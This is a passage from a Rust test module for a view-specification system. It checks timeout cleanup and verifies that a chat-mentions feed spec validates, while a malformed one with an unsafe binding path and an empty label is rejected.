            assert!(t0.elapsed() < Duration::from_secs(3), "timeout did not terminate promptly");
            assert!(errs.iter().any(|d| d.code == "tsc_timeout"), "expected tsc_timeout, got {errs:?}");

            // RAII tempdir must leave zero leftover directories under work_root.
            let remaining: Vec<_> = std::fs::read_dir(&work_root).unwrap().collect();
            assert!(remaining.is_empty(), "leftover temp entries under work_root: {remaining:?}");
        }
    }

    #[test]
    fn viewspec_validates_feed_atom_and_rejects_bad_paths() {
        let valid_feed = r#"{
            "v": 1,
            "id": "team-mentions-feed",
            "title": "Team Chat Mentions",
            "layout": "split",
            "sources": {
                "mentions": { "read": { "Nodes": { "tags": ["chat_mention"], "limit": 50 } } }
            },
            "atoms": [
                {
                    "kind": "feed",
                    "region": "main",
                    "source": "mentions",
                    "row_key": "$row.id",
                    "author": "$row.body.sender",
                    "timestamp": "$row.body.date",
                    "body": "$row.body.snippet",
                    "role": "$row.body.space_label",
                    "chips": ["$row.body.status"],
                    "unread": "$row.body.status",
                    "empty_label": "No mentions yet",
                    "select_as": "mention"
                }
            ]
        }"#;
        let ok = verify_view_spec_json(valid_feed, false);
        assert!(ok.is_ok(), "valid feed ViewSpec failed verification: {:?}", ok.err());

        let bad_feed = r#"{
            "v": 1,
            "title": "Bad Feed",
            "sources": { "mentions": { "read": { "Nodes": { "tags": ["chat_mention"] } } } },
            "atoms": [{
                "kind": "feed",
                "source": "mentions",
                "row_key": "$row.__proto__",
                "author": "$row.body.sender",
                "body": "$row.body.snippet",
                "empty_label": ""
            }]
        }"#;
        let errs = verify_view_spec_json(bad_feed, false).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "invalid_binding_path"), "got {errs:?}");
        assert!(errs.iter().any(|d| d.code == "missing_empty_label"), "got {errs:?}");
    }
}
